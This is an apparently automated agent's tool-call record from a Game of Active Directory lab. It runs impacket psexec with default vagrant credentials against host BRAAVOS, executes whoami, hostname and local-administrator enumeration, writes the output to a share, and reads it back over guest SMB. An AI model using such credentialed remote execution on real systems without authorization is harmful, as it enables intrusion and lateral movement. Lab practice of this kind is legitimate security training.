# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 psexec 将 BRAAVOS 身份输出写入共享并回读","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/goad \u0026\u0026 echo '=== psexec redirect to share ==='; timeout 120 python3 ~/.local/bin/psexec.py vagrant:vagrant@192.168.56.23 'cmd /c whoami \u003e C:\\shares\\all\\id23.txt 2\u003e\u00261 \u0026 hostname \u003e\u003e C:\\shares\\all\\id23.txt \u0026 net localgroup administrators \u003e\u003e C:\\shares\\all\\id23.txt 2\u003e\u00261' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -10; sleep 8; cat \u003e /tmp/goad/read23b.py \u003c\u003c'PY'\nfrom impacket.smbconnection import SMBConnection\nimport io\nc=SMBConnection('192.168.56.23','192.168.56.23',sess_port=445,timeout=15); c.login('Guest','')\nnames=[f.get_longname() for f in c.listPath('all','*')]\nprint('files:', names)\nif 'id23.txt' in names:\n    buf=io.BytesIO(); c.getFile('all','id23.txt',buf.write)\n    print('--- id23.txt ---'); print(buf.getvalue().decode('utf-8','replace'))\nc.logoff()\nPY\npython3 /tmp/goad/read23b.py 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn'","timeout":220},"identifier":"braavos_psexec_redirect"}
```

